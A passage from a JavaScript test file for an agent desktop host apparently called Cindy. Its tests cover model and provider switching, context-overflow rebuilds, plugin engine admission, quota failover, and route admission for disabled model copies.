  const r = await modelChangeRuntime(t, { log: { warn: (message, details) => diagnostics.push([message, details]) } });
  const id = 'l342-config-follow';
  const models = ['big', 'small'].map(model => ({ ...switchModel(model), efforts: ['medium', 'high'], defaultEffort: 'medium' }));
  r.views.current = ['prov-a', 'prov-b'].map(id => ({ ...switchViews('claude-code')[0], id, models: { 'claude-code': models } }));
  await r.createTask(id);
  await r.selection.setEffort(id, 'high');
  const live = await r.runTurn(id, 'initial');
  const configured = { sameAgentSelection: true, configStaged: true,
    targetAgentKind: 'claude-code', model: 'small', providerId: 'prov-b', effort: 'medium', fastMode: false };
  await r.selection.pendingSwitches.set(id, configured);
  live.requiresModelSwitchRebuild = async () => { live.running = true; return true; };
  t.mock.timers.enable({ apis: ['setTimeout'] });
  await r.h.queue.enqueue(id, { clientId: 'next', text: 'next' });
  await settleUntil(() => r.selection.hasPendingCredentialSwitch(id) ||
    r.h.queue.projection(id).credentialSwitchWait || r.h.queue.projection(id).error || r.userRows(id).length > 1,
    'the real send attempts to land the configured route');
  assert.equal(r.selection.hasPendingCredentialSwitch(id), false,
    'a followed setting is not a credential registration');
  assert.equal(r.h.queue.projection(id).credentialSwitchWait?.clientId, 'next', JSON.stringify(diagnostics));
  assert.deepEqual(r.selection.pendingSwitches.get(id), configured);
  assert.equal(r.row(id).provider_id, 'prov-a');
  assert.equal(r.userRows(id).length, 1);

  live.requiresModelSwitchRebuild = async () => true;
  live.running = false;
  await r.selection.onTurnSettled(id);
  t.mock.timers.tick(10_000);
  const projection = () => r.h.queue.projection(id);
  await settleUntil(() => r.h.maker.getSession(id)?.sent.includes('next') || projection().error,
    'the next send lands the original config intent');
  assert.deepEqual(projection().error ?? null, null, JSON.stringify(diagnostics));
  assert.equal(r.row(id).provider_id, 'prov-b');
  assert.equal(r.selection.projectIntent(id), null);
  assert.equal(r.userRows(id).length, 2);
  assert.deepEqual(r.h.events.filter(e => e.channel?.startsWith('maker:session-credential-switch-')), []);
});


test('model change at send: a pick made during a turn that overflows lands on the recovery replay, with one rebuild', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  await r.createTask('combo');
  await r.h.queue.enqueue('combo', { clientId: 'combo-1', text: 'long task' });
  await waitFor(() => r.h.maker.sessions.get('combo')?.sent.length === 1);
  const first = r.h.maker.sessions.get('combo');
  r.db.db.prepare('UPDATE sessions SET sdk_session_id = ?, context_tokens = ? WHERE id = ?').run('native-combo', 95_000, 'combo');
  const stamp = { sessionTurnGeneration: first.generation, sessionInstanceId: first.instanceId };
  first.emit({ type: 'status', data: { isRunning: true }, ...stamp });
  const picked = await r.selection.setModel('combo', 'small', undefined, undefined, undefined);
  assert.equal(picked.pendingUntilSend, true, 'a pick during a turn waits for the next send');
  first.emit({ type: 'error', data: OVERFLOW, ...stamp });
  await waitFor(() => { const next = r.h.maker.sessions.get('combo'); return next && next !== first && next.sent.length === 1; });
  const replayed = r.h.maker.sessions.get('combo');
  assert.equal(replayed.options.model, 'small', 'the replay runs on the picked model');
  assert.match(replayed.sent[0], /long task$/, 'the user\'s message is replayed once, after the rebuild summary');
  assert.equal(r.row('combo').model, 'small');
  assert.equal(r.row('combo').context_tokens, 0, 'the overflow rebuild reset the usage before the landing');
  assert.deepEqual(r.rebuilds('combo').map(marker => marker.reason), ['context-overflow'], 'one rebuild, no second one for the window');
  assert.equal(r.selection.projectIntent('combo') ?? null, null, 'the pick is spent');
  assert.deepEqual(r.landings.filter(id => id === 'combo'), ['combo', 'combo'], 'the hook runs for the first send and the replay');
  const projection = r.h.queue.projection('combo');
  assert.equal(projection.error ?? null, null);
  assert.equal(projection.recovery ?? null, null);
  assert.equal(await r.h.queue.inputStatus('combo', 'combo-1'), 'running', 'a reconnecting client sees the input running');
  assert.equal(r.userRows('combo').length, 1, 'the replay writes no second user row');
  assert.equal(r.db.db.prepare("SELECT COUNT(*) AS n FROM messages WHERE session_id = 'combo' AND role = 'error'").get().n, 0);
});

test('model change at send: a model the provider renamed moves to its new id before the runtime starts', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  await r.createTask('renamed');
  r.rename('big', 'xai/big');
  await r.h.queue.enqueue('renamed', { clientId: 'renamed-1', text: 'first' });
  await waitFor(() => r.h.maker.sessions.get('renamed')?.sent.length === 1);
  assert.equal(r.row('renamed').model, 'xai/big', 'the task row takes the new id');
  assert.equal(r.h.maker.sessions.get('renamed').options.model, 'xai/big', 'the runtime starts on the new id');
  assert.equal(r.userRows('renamed').length, 1);
  assert.equal(r.h.queue.projection('renamed').error ?? null, null);
});

test('model change at send: a pick waiting for the send lands before the rename, which then has nothing to do', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  await r.createTask('renamed-pick');
  await r.selection.setModel('renamed-pick', 'small', undefined, undefined, undefined);
  r.rename('big', 'xai/big');
  await r.h.queue.enqueue('renamed-pick', { clientId: 'renamed-pick-1', text: 'first' });
  await waitFor(() => r.h.maker.sessions.get('renamed-pick')?.sent.length === 1);
  assert.equal(r.row('renamed-pick').model, 'small', 'the pick landed; the saved model was not renamed');
  assert.equal(r.h.maker.sessions.get('renamed-pick').options.model, 'small');
  assert.equal(r.selection.projectIntent('renamed-pick') ?? null, null);
});

test('model change at send: a released Pi task resumes to check its window, then rebuilds for the smaller one', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t, { agent: 'pi' });
  await r.createTask('cold-pi');
  const started = [];
  const create = r.h.maker.createSession.bind(r.h.maker);
  r.h.maker.createSession = async opts => {
    started.push({ model: opts.model, resumeSessionId: opts.resumeSessionId });
    const session = await create(opts);
    session.getUsageSnapshot = () => ({ tokenUsage: 0, contextTokens: 95_000, contextWindow: 200_000, costUsd: 0 });
    session.previewModelSwitch = async model => ({ action: 'hot', targetContextWindow: SWITCH_WINDOWS[model] ?? null, windowVerified: true });
    return session;
  };
  await r.runTurn('cold-pi', 'cold-pi-1', { contextTokens: 95_000, contextWindow: 200_000 });
  await r.h.maker.closeSession('cold-pi');
  await r.selection.setModel('cold-pi', 'small', undefined, undefined, undefined);
  await r.h.queue.enqueue('cold-pi', { clientId: 'cold-pi-2', text: 'next' });
  await waitFor(() => r.h.maker.sessions.get('cold-pi')?.sent.length === 1 || r.h.queue.projection('cold-pi').error);
  assert.equal(r.h.queue.projection('cold-pi').error ?? null, null);
  assert.deepEqual(started, [
    { model: 'big', resumeSessionId: undefined },
    { model: 'big', resumeSessionId: 'native-cold-pi-1' },
    { model: 'small', resumeSessionId: undefined },
  ]);
  assert.deepEqual(r.rebuilds('cold-pi').map(marker => marker.reason), ['model-window-switch']);
  assert.equal(r.row('cold-pi').model, 'small');
  assert.equal(r.h.maker.sessions.get('cold-pi').options.model, 'small');
  assert.equal(r.selection.projectIntent('cold-pi') ?? null, null);
});

test('model change at send: the context rollover resumes a released Pi task to read its window', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t, { agent: 'pi' });
  await r.createTask('cold-pi-rollover');
  const started = [];
  const create = r.h.maker.createSession.bind(r.h.maker);
  r.h.maker.createSession = async opts => {
    started.push({ model: opts.model, resumeSessionId: opts.resumeSessionId });
    const session = await create(opts);
    session.getUsageSnapshot = () => ({ tokenUsage: 0, contextTokens: 10_000, contextWindow: 200_000, costUsd: 0 });
    return session;
  };
  await r.runTurn('cold-pi-rollover', 'cold-pi-rollover-1', { contextTokens: 10_000, contextWindow: 200_000 });
  await r.h.maker.closeSession('cold-pi-rollover');
  const answer = await r.h.queue.contextRecoveryRollover().prepareModelWindowSwitch('cold-pi-rollover', {
    contextWindow: SWITCH_WINDOWS.small, recheckTargetPressure: true });
  assert.notEqual(answer, 'unknown-context');
  assert.deepEqual(started.at(-1), { model: 'big', resumeSessionId: 'native-cold-pi-rollover-1' },
    'the released runtime is resumed to read its window');
});

test('model change at send: a cold Pi task whose custom provider was deleted recovers on a healthy provider via owner and rebuild paths', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t, { agent: 'pi' });
  const deletedProvider = 'prov-a';
  const healthyProvider = 'local-healthy0000000000000000000002';
  const started = [];
  const create = r.h.maker.createSession.bind(r.h.maker);
  let deleted = false;
  r.h.maker.createSession = async opts => {
    started.push({ model: opts.model, providerId: opts.providerId, resumeSessionId: opts.resumeSessionId });
    if (deleted && opts.providerId === deletedProvider) {
      throw new AgentStartupStoppedError(
        new PiByomRouteAbsentError(
          deletedProvider,
          `BYOM provider '${deletedProvider}' absent; refusing to fall back to the Cindy gateway`,
        ),
      );
    }
    const session = await create(opts);
    session.getUsageSnapshot = () => ({ tokenUsage: 0, contextTokens: 50_000, contextWindow: 200_000, costUsd: 0 });
    return session;
  };

  await r.createTask('deleted-pi-owner');
  await r.runTurn('deleted-pi-owner', 'deleted-pi-owner-1', { contextTokens: 50_000, contextWindow: 200_000 });
  await r.h.maker.closeSession('deleted-pi-owner');

  await r.createTask('deleted-pi-rebuild');
  await r.runTurn('deleted-pi-rebuild', 'deleted-pi-rebuild-1', { contextTokens: 95_000, contextWindow: 200_000 });
  await r.h.maker.closeSession('deleted-pi-rebuild');

  deleted = true;
  r.views.current = [{
    id: healthyProvider,
    connected: true,
    agents: ['pi'],
    source: 'user',
    routing: { pi: {} },
    models: { pi: ['big', 'small'].map(switchModel) },
  }];
  forgetSessionLastLiveUsage('deleted-pi-owner');
  forgetSessionLastLiveUsage('deleted-pi-rebuild');

  await r.h.queue.enqueue('deleted-pi-owner', { clientId: 'deleted-pi-owner-direct', text: 'direct without switch' });
  await waitFor(() => r.h.queue.projection('deleted-pi-owner').error);
  assert.equal(r.h.maker.sessions.get('deleted-pi-owner'), undefined);
  assert.equal(r.row('deleted-pi-owner').provider_id, deletedProvider);

  const ownerPick = await r.selectFromPhone('deleted-pi-owner', 'big', healthyProvider);
  assert.equal(ownerPick.body.pendingUntilSend, true);
  await r.h.queue.retryLastError('deleted-pi-owner');
  await waitFor(() => r.h.maker.sessions.get('deleted-pi-owner')?.sent.length === 1 || Boolean(r.h.queue.projection('deleted-pi-owner').error));
  assert.equal(r.h.queue.projection('deleted-pi-owner').error ?? null, null);
  assert.equal(r.row('deleted-pi-owner').provider_id, healthyProvider);
  assert.equal(r.row('deleted-pi-owner').model, 'big');
  assert.equal(r.h.maker.sessions.get('deleted-pi-owner').options.providerId, healthyProvider);
  assert.deepEqual(r.rebuilds('deleted-pi-owner'), []);

  await r.selection.setModel('deleted-pi-rebuild', 'small', healthyProvider, undefined, undefined);
  await r.h.queue.enqueue('deleted-pi-rebuild', { clientId: 'deleted-pi-rebuild-2', text: 'continue after shrink rebuild' });
  await waitFor(() => r.h.maker.sessions.get('deleted-pi-rebuild')?.sent.length === 1 || r.h.queue.projection('deleted-pi-rebuild').error);
  assert.equal(r.h.queue.projection('deleted-pi-rebuild').error ?? null, null);
  assert.equal(r.row('deleted-pi-rebuild').provider_id, healthyProvider);
  assert.equal(r.row('deleted-pi-rebuild').model, 'small');
  assert.deepEqual(r.rebuilds('deleted-pi-rebuild').map(marker => marker.reason), ['model-window-switch']);
  assert.equal(r.h.maker.sessions.get('deleted-pi-rebuild').options.providerId, healthyProvider);
  assert.equal(started.some(entry => entry.providerId === healthyProvider && entry.model === 'big'), true);
  assert.equal(started.some(entry => entry.providerId === healthyProvider && entry.model === 'small' && entry.resumeSessionId === undefined), true);
});

async function declarePluginEngineFixture(t, { id = 'dsh-acp', name = 'DeepSeek ACP', harness = 'dsh', model = 'deepseek-v4' } = {}) {
  const { configurePluginHarnessRegistry, reconcilePluginHarnesses } = await import('../../../desktop/src/main/cindy-brain/pluginHarnesses.ts');
  const { validateGhostManifest } = await import('../../../desktop/src/shared/ghost.ts');
  const { installedGhostStoragePart } = await import('../../../desktop/src/shared/pluginIdentity.ts');
  let listedGhosts = [];
  let availability = {};
  configurePluginHarnessRegistry({
    listGhosts: () => listedGhosts,
    isAvailable: () => true,
    readAvailability: (id) => availability[id] ?? {},
    uiLocale: () => 'en',
    spawn: async () => { throw new Error('unused in switch admission test'); },
  });
  reconcilePluginHarnesses([]);
  t.after(() => {
    listedGhosts = [];
    availability = {};
    reconcilePluginHarnesses([]);
  });

  const parsed = validateGhostManifest({
    schemaVersion: 3, minCindyVersion: '0.1.61', id, name, version: '1.0.0', entry: 'main.js',
    node: { entry: 'worker.js', protocol: 'json-rpc-stdio', entries: ['acp.js'] },
    harnesses: [{ id: harness, name, protocol: 'acp', entry: 'acp.js' }],
  });
  if (!parsed.ok) throw new Error(parsed.reason);
  const ghost = {
    manifest: parsed.manifest,
    dir: path.join(os.tmpdir(), `fixture-${id}`),
    enabled: true,
    approval: { state: 'approved', revision: '00000000-0000-4000-8000-000000000001' },
    approvedHarnesses: [harness],
    approvedNode: true,
  };
  const ghostKey = installedGhostStoragePart(ghost);
  const providerId = `acp-plugin:${ghostKey}:${harness}`;
  const enable = () => {
    listedGhosts = [ghost];
    availability = {
      [ghostKey]: {
        harnesses: [{
          id: harness, available: true, version: '0.3.0',
          models: [{ id: model, name: model, efforts: ['low', 'high'], defaultEffort: 'high' }],
        }],
      },
    };
    reconcilePluginHarnesses(listedGhosts);
  };
  return { providerId, enable };
}

test('switching to and from a plugin engine follows live plugin engine admission on the Host', async t => {
  const r = await modelChangeRuntime(t);
  await r.createTask('switch-to-acp');
  const { providerId: acpProviderId, enable } = await declarePluginEngineFixture(t);

  await assert.rejects(r.selection.switchAgent({
    sessionId: 'switch-to-acp', targetAgentKind: 'acp', model: 'deepseek-v4',
    providerId: acpProviderId,
  }), /停用或卸载/);
  assert.equal(r.row('switch-to-acp').agent_kind, 'cc');
  assert.equal(r.selection.projectIntent('switch-to-acp') ?? null, null);

  enable();

  const pickedAcp = await r.selection.switchAgent({
    sessionId: 'switch-to-acp', targetAgentKind: 'acp', model: 'deepseek-v4',
    providerId: acpProviderId, effort: 'low',
  });
  assert.equal(pickedAcp.deferred, true, 'switch to ACP stages a pending intent until next send');
  assert.equal(r.selection.projectIntent('switch-to-acp')?.targetAgentKind, 'acp');
  assert.equal(r.selection.projectIntent('switch-to-acp')?.providerId, acpProviderId);

  await r.h.queue.enqueue('switch-to-acp', { clientId: 'acp-1', text: 'hello acp' });
  await waitFor(() => r.h.maker.sessions.get('switch-to-acp')?.sent.length === 1);
  const acpSession = r.h.maker.sessions.get('switch-to-acp');
  assert.equal(acpSession.agentKind, 'acp');
  assert.equal(acpSession.options.providerId, acpProviderId);
  assert.equal(acpSession.options.model, 'deepseek-v4');
  assert.equal(r.row('switch-to-acp').agent_kind, 'acp');
  acpSession.emit({ type: 'done', data: {}, sessionTurnGeneration: acpSession.generation, sessionInstanceId: acpSession.instanceId });
  await waitFor(() => !r.h.queue.projection('switch-to-acp').active);

  const pickedClaude = await r.selection.switchAgent({
    sessionId: 'switch-to-acp', targetAgentKind: 'claude-code', model: 'big', providerId: 'prov-a',
  });
  assert.equal(pickedClaude.deferred, true);
  await r.h.queue.enqueue('switch-to-acp', { clientId: 'cc-back-1', text: 'back to claude' });
  await waitFor(() => {
    const next = r.h.maker.sessions.get('switch-to-acp');
    return next && next !== acpSession && next.sent.length === 1;
  });
  assert.equal(r.h.maker.sessions.get('switch-to-acp').agentKind, 'claude-code');
  assert.equal(r.row('switch-to-acp').agent_kind, 'cc');
});

test('model group quota failover keeps the later ACP error bound to its own receipt', async t => {
  const id = 'fb-0218-quota-failover';
  const model = 'synthetic-agy-model';
  const { providerId, enable } = await declarePluginEngineFixture(t, {
    id: 'cindy-antigravity-acp', name: 'Antigravity', harness: 'agy', model,
  });
  enable();
  const candidate = { agentKind: 'acp', agentDeviceId: null, providerId, model, effort: null, fastMode: false };
  const diagnostics = [];
  const log = Object.fromEntries(['debug', 'info', 'warn', 'error'].map(level =>
    [level, (message, fields) => diagnostics.push([message, fields])]));
  const r = await modelChangeRuntime(t, {
    agent: 'pi',
    log,
    queue: { log, readModelGroupAutoSwitchMode: async () => 'enabled' },
    modelGroups: {
      projectBinding: () => null,
      readBeforeSendSessionRow: async () => null,
      readFallbackCandidate: async (_id, current) => ({ candidate: current.providerId === 'prov-a' ? candidate : null }),
    },
  });
  await r.createTask(id);
  const emit = (session, type, data) => session.emit({
    type, data, source: session.agentKind,
    sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId,
  });
  await r.h.queue.enqueue(id, { clientId: 'first-attempt', text: 'first' });
  await waitFor(() => r.h.maker.getSession(id)?.sent.length === 1);
  const first = r.h.maker.getSession(id);
  assert.equal(first.options.providerId, 'prov-a');
  emit(first, 'error', { message: 'Source A quota exhausted', reason: 'provider_quota_limit', isTerminal: true });
  await waitFor(() => r.row(id).provider_id === providerId
    && (r.h.maker.getSession(id)?.sent.length || !r.h.queue.isTurnRunning(id)))
    .catch(() => assert.fail(JSON.stringify(diagnostics)));
  if (!r.h.maker.getSession(id)?.sent.length) await r.h.queue.enqueue(id, { clientId: 'success-attempt', text: 'success' });
  await waitFor(() => r.h.maker.getSession(id)?.options.providerId === providerId && r.h.maker.getSession(id)?.sent.length);
  const acp = r.h.maker.getSession(id);
  emit(acp, 'text', { text: 'Synthetic success', isFinal: true });
  emit(acp, 'done', { stopReason: 'end_turn' });
  await waitFor(() => !r.h.queue.isTurnRunning(id));
  await r.h.queue.enqueue(id, { clientId: 'next-attempt', text: 'next' });
  await waitFor(() => r.h.maker.getSession(id)?.options.providerId === providerId && r.h.maker.getSession(id)?.sent.at(-1)?.endsWith('next'));
  const next = r.h.maker.getSession(id);
  const usageResetAt = 1_900_000_000_000;
  setSessionProvider(id, 'prov-a');
  emit(next, 'error', { message: 'Individual quota reached.', reason: 'acp-usage-limit', isTerminal: true,
    providerId: next.options.providerId, usageResetAt });
  const live = r.h.events.find(event => event.type === 'error' && event.sessionId === id && event.event.data?.reason === 'acp-usage-limit');
  assert.ok(live?.event.data.errorInstanceId);
  const matchingReceipt = () => r.h.events.find(event => event.type === 'error_persisted' && event.sessionId === id
    && event.errorInstanceId === live.event.data.errorInstanceId);
  await waitFor(matchingReceipt);
  const receipt = matchingReceipt();
  assert.ok(receipt?.persistId);
  const row = r.db.db.prepare("SELECT content FROM messages WHERE session_id = ? AND client_id = ? AND role = 'error'")
    .get(id, receipt.persistId);
  const stored = JSON.parse(row.content);
  t.diagnostic(JSON.stringify({ sessionId: id, errorInstanceId: live.event.data.errorInstanceId, persistId: receipt.persistId,
    requestProviderId: next.options.providerId, liveProviderId: live.event.data.providerId, historyProviderId: stored.providerId,
    usageResetAt: stored.usageResetAt }));
  assert.deepEqual([live.event.data.providerId, stored.providerId, stored.usageResetAt], [providerId, providerId, usageResetAt]);
});

test('model change at send: an engine pick that cannot land lets the send go on, and lands on a later send', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  await r.createTask('cross');
  r.views.current = [...r.views.current, { ...switchViews('codex')[0], id: 'prov-b', models: { codex: [switchModel('gpt-x')] } }];
  const picked = await r.selection.switchAgent({ sessionId: 'cross', targetAgentKind: 'codex', model: 'gpt-x', providerId: 'prov-b' });
  assert.equal(picked.deferred, true, 'an engine pick waits for the send');
  const views = r.views.current;
  r.views.current = views.map(view => ({ ...view, agents: [...view.agents, 'codex'],
    models: { ...view.models, codex: [{ ...switchModel('gpt-x'), disabled: true }] } }));
  await r.h.queue.enqueue('cross', { clientId: 'cross-1', text: 'first' });
  await waitFor(() => r.h.maker.sessions.get('cross')?.sent.length === 1);
  const first = r.h.maker.sessions.get('cross');
  assert.equal(first.agentKind, 'claude-code', 'the send goes on with the current engine');
  assert.equal(first.options.model, 'big');
  assert.equal(r.row('cross').agent_kind, 'cc');
  assert.equal(r.h.queue.projection('cross').error ?? null, null, 'no error for the send');
  assert.equal(r.selection.projectIntent('cross')?.targetAgentKind, 'codex', 'the pick stays for the next send');
  const routes = () => r.db.db.prepare("SELECT agent_meta FROM messages WHERE session_id = ? AND role = 'user' ORDER BY rowid")
    .all('cross').map(row => JSON.parse(row.agent_meta ?? '{}').dispatchRoute);
  const firstRoute = routes()[0];
  assert.deepEqual(firstRoute && { ...firstRoute, switchError: undefined }, {
    agentKind: 'claude-code', model: 'big', providerId: 'prov-a', agentDeviceId: null,
    selected: { agentKind: 'codex', model: 'gpt-x', providerId: 'prov-b', agentDeviceId: null },
    switchError: undefined,
  });
  assert.ok(firstRoute.switchError, 'the failed preparation reason stays with this input');
  first.emit({ type: 'done', data: {}, sessionTurnGeneration: first.generation, sessionInstanceId: first.instanceId });
  await waitFor(() => !r.h.queue.projection('cross').active);
  r.views.current = views;
  await r.h.queue.enqueue('cross', { clientId: 'cross-2', text: 'second' });
  await waitFor(() => { const next = r.h.maker.sessions.get('cross'); return next && next !== first && next.sent.length === 1; });
  const next = r.h.maker.sessions.get('cross');
  assert.equal(next.agentKind, 'codex', 'the next send lands the engine pick');
  assert.equal(next.options.model, 'gpt-x');
  assert.equal(next.options.providerId, 'prov-b');
  assert.equal(r.row('cross').agent_kind, 'codex');
  assert.equal(r.selection.projectIntent('cross') ?? null, null);
  assert.equal(r.userRows('cross').length, 2);
  assert.deepEqual(routes()[0], firstRoute, 'later successful selection does not change the first input');
  assert.equal(routes()[1], undefined, 'a normal send without fallback does not attach dispatchRoute');
});

const withDisabledCopy = (views, agent, providerId, modelId) => views.map(view => (view.id !== providerId ? view : {
  ...view, models: { ...view.models, [agent]: view.models[agent].map(entry => (entry.id === modelId ? { ...entry, disabled: true } : entry)) },
}));
const nativeDefaultDisabledViews = agent => [
  ...withDisabledCopy(switchViews(agent).map(view => ({ ...view, id: 'xd' })), agent, 'xd', 'big'),
  ...switchViews(agent),
];
const createTaskOn = (id, providerId) => new OwnerSessionStorage({ db: () => getCurrentDbClientSnapshot().client }).create({
  id, title: 'Route admission fixture', agentKind: 'claude-code', model: 'big', providerId, workDir: process.cwd() });

test('route admission: a send to a task whose model copy is disabled starts no runtime', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  await r.createTask('disabled');
  r.views.current = withDisabledCopy(r.views.current, 'claude-code', 'prov-a', 'big');
  await r.h.queue.enqueue('disabled', { clientId: 'disabled-1', text: 'first' });
  await waitFor(() => r.h.queue.projection('disabled').error);
  assert.match(r.h.queue.projection('disabled').error, /\[INVALID_PARAMS\] provider "prov-a" is disabled for model "big"/);
  assert.equal(r.h.maker.sessions.get('disabled'), undefined, 'no runtime started');
  assert.deepEqual(r.h.queue.projection('disabled').pendingQueue.map(item => item.clientId), ['disabled-1']);
});

test('route admission: a verified resume of the stored route starts although its copy was disabled later', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  await r.createTask('resume');
  const first = await r.runTurn('resume', 'resume-1');
  await r.h.maker.closeSession('resume');
  r.views.current = withDisabledCopy(r.views.current, 'claude-code', 'prov-a', 'big');
  await r.h.queue.enqueue('resume', { clientId: 'resume-2', text: 'next' });
  await waitFor(() => { const next = r.h.maker.sessions.get('resume'); return next && next !== first && next.sent.length === 1; });
  const next = r.h.maker.sessions.get('resume');
  assert.equal(next.options.resumeSessionId, 'native-resume-1');
  assert.equal(next.options.providerId, 'prov-a');
  assert.equal(r.h.queue.projection('resume').error ?? null, null);
});

test('route admission: a disabled native default is rerouted before the start, saved, and kept', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  r.views.current = nativeDefaultDisabledViews('claude-code');
  await createTaskOn('reroute', null);
  const first = await r.runTurn('reroute', 'reroute-1');
  assert.equal(first.options.providerId, 'prov-a', 'the runtime starts on the enabled copy');
  assert.equal(getSessionProvider('reroute'), 'prov-a', 'the provider frozen at the start');
  assert.equal(r.row('reroute').provider_id, 'prov-a', 'the task row takes the start provider');
  await r.h.queue.enqueue('reroute', { clientId: 'reroute-2', text: 'again' });
  await waitFor(() => first.sent.length === 2);
  assert.equal(first.options.providerId, 'prov-a', 'the live runtime keeps the enabled copy');
  first.emit({ type: 'done', data: {}, sessionTurnGeneration: first.generation, sessionInstanceId: first.instanceId });
  await waitFor(() => !r.h.queue.projection('reroute').active);
  await r.h.maker.closeSession('reroute');
  await r.h.queue.enqueue('reroute', { clientId: 'reroute-3', text: 'later' });
  await waitFor(() => { const next = r.h.maker.sessions.get('reroute'); return next && next !== first && next.sent.length === 1; });
  const next = r.h.maker.sessions.get('reroute');
  assert.equal(next.options.resumeSessionId, 'native-reroute-1');
  assert.equal(next.options.providerId, 'prov-a', 'the resume starts on the enabled copy');
});

test('route admission: a plugin page restore is refused on a disabled copy, or started and saved on the rerouted copy', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  await r.createTask('restore');
  r.views.current = withDisabledCopy(r.views.current, 'claude-code', 'prov-a', 'big');
  await assert.rejects(r.h.queue.restoreSession('restore', async () => {}),
    /\[INVALID_PARAMS\] provider "prov-a" is disabled for model "big"/);
  assert.equal(r.h.maker.sessions.get('restore'), undefined);
  r.views.current = nativeDefaultDisabledViews('claude-code');
  await createTaskOn('restore-reroute', null);
  const restored = await r.h.queue.restoreSession('restore-reroute', async () => {});
  assert.equal(restored.options.providerId, 'prov-a');
  assert.equal(r.row('restore-reroute').provider_id, 'prov-a');
});

test('cold restore supplies the persisted read and write directories to session creation', async t => {
  const r = await modelChangeRuntime(t, { queue: {
    readSessionExtraDirs: readSessionExtraDirsFromDb,
    readSessionWritableDirs: readSessionWritableDirsFromDb,
  } });
  await r.createTask('context');
  r.db.db.prepare('UPDATE sessions SET extra_dirs = ?, writable_dirs = ? WHERE id = ?')
    .run(JSON.stringify(['/read', 'cindy-library:/library']), JSON.stringify(['/write']), 'context');
  const restored = await r.h.queue.restoreSession('context', async () => {});
  assert.deepEqual(restored.options.extraDirs, ['/read', '/library']);
  assert.deepEqual(restored.options.writableDirs, ['/write']);
});

test('route admission: a restore revoked while its runtime starts saves no provider', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  r.views.current = nativeDefaultDisabledViews('claude-code');
  await createTaskOn('restore-revoked', null);
  let revoked = false;
  const create = r.h.maker.createSession;
  r.h.maker.createSession = async (...args) => { const session = await create(...args); revoked = true; return session; };
  await assert.rejects(r.h.queue.restoreSession('restore-revoked', async () => {
    await Promise.resolve();
    if (revoked) throw new Error('page grant revoked');
  }), /page grant revoked/);
  assert.equal(r.row('restore-revoked').provider_id, null);
  assert.equal(r.h.maker.getSession('restore-revoked'), null, 'no live runtime remains for a later restore to reuse');
});

const deviceLinkCreate = (r, groups = {}, stored = {}) => {
  const rows = [];
  const started = [];
  const ports = {
    serverDeps: { createSession: async input => { rows.push(input); await createTaskOn('created', input.providerId ?? null); return { id: 'created' }; } },
    readStoredSession: async id => stored[id] ?? null,
    isPiSelectionInvalid: () => false,
    getAgentGraph: () => ({ maker: { createSession: async opts => { started.push(opts); return r.h.maker.createSession(opts); } } }),
    assertProviderExecutionSupported: createHostProviderExecutionCheck({
      hostProviderBindings: { readProviderGroupBinding: () => null },
      hostProviderGroups: { readProviderGroup: providerId => groups[providerId] ?? null },
    }),
    admitLocalRoute: opts => r.selection.admitLocalRoute(opts),
  };
  const input = providerId => ({ agentKind: 'claude-code', model: 'big', workingDir: process.cwd(), providerId });
  return { ports, rows, started, input };
};

test('route admission: a Device Link create is refused before its row, or created on the rerouted copy', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  const { ports, rows, started, input } = deviceLinkCreate(r);
  const changes = () => r.db.db.prepare('SELECT total_changes() AS count').get().count;
  const before = changes();
  const noEngineGraph = {
    maker: { ...ports.getAgentGraph().maker, listAvailableAgents: () => [] },
    hasEngine: () => false,
  };
  await assert.rejects(createHostRuntimeSession({ ...ports, getAgentGraph: () => null }, input('prov-a')), {
    code: 'PRECONDITION_FAILED',
    message: '[PRECONDITION_FAILED] Agent runtime is not ready',
  });
  await assert.rejects(createHostRuntimeSession({ ...ports, getAgentGraph: () => noEngineGraph }, input('prov-a')), {
    code: 'PRECONDITION_FAILED',
    message: /^\[PRECONDITION_FAILED\] binary_not_ready: No Agent engine is available/,
  });
  assert.deepEqual(rows, []);
  assert.deepEqual(started, []);
  await assert.rejects(createHostRuntimeSession({
    ...ports,
    getAgentGraph: () => noEngineGraph,
    isPiSelectionInvalid: () => true,
  }, input('prov-a')), {
    code: 'PRECONDITION_FAILED',
    message: /^\[PRECONDITION_FAILED\] pi_selection_invalid:/,
  });
  assert.deepEqual(rows, []);
  assert.deepEqual(started, []);
  assert.equal(r.row('created'), undefined);
  assert.equal(changes(), before, 'refusals leave the owner SQLite unchanged');
  ports.isPiSelectionInvalid = () => true;
  r.views.current = withDisabledCopy(r.views.current, 'claude-code', 'prov-a', 'big');
  await assert.rejects(createHostRuntimeSession(ports, input('prov-a')), /\[INVALID_PARAMS\] provider "prov-a" is disabled for model "big"/);
  assert.equal(rows.length, 0, 'no task row');
  assert.equal(started.length, 0, 'no runtime');
  r.views.current = nativeDefaultDisabledViews('claude-code');
  await createHostRuntimeSession(ports, input(null));
  assert.equal(rows[0].providerId, 'prov-a', 'the row is created with the enabled copy');
  assert.equal(r.row('created').provider_id, 'prov-a');
  assert.equal(started[0].providerId, 'prov-a');
});

test('Device Link create: a retried id reuses its stored task row instead of inserting again', { timeout: 30_000 }, async t => {
  const r = await modelChangeRuntime(t);
  await createTaskOn('retried', 'prov-a');
  const dir = process.cwd();
  const row = { status: 'active', workingDir: dir, agentKind: 'cc', model: 'big', providerId: 'prov-a', sdkSessionId: 'native-retried' };
  const { ports, rows, started, input } = deviceLinkCreate(r, {}, { retried: row });
  const created = await createHostRuntimeSession(ports, { ...input('prov-a'), id: 'retried' });
  assert.equal(created.sessionId, 'retried');
  assert.equal(rows.length, 0, 'no second task row');
  assert.equal(started.length, 1, 'the runtime is started for the stored row');
  assert.equal(started[0].resumeSessionId, 'native-retried', 'it resumes the stored native conversation');
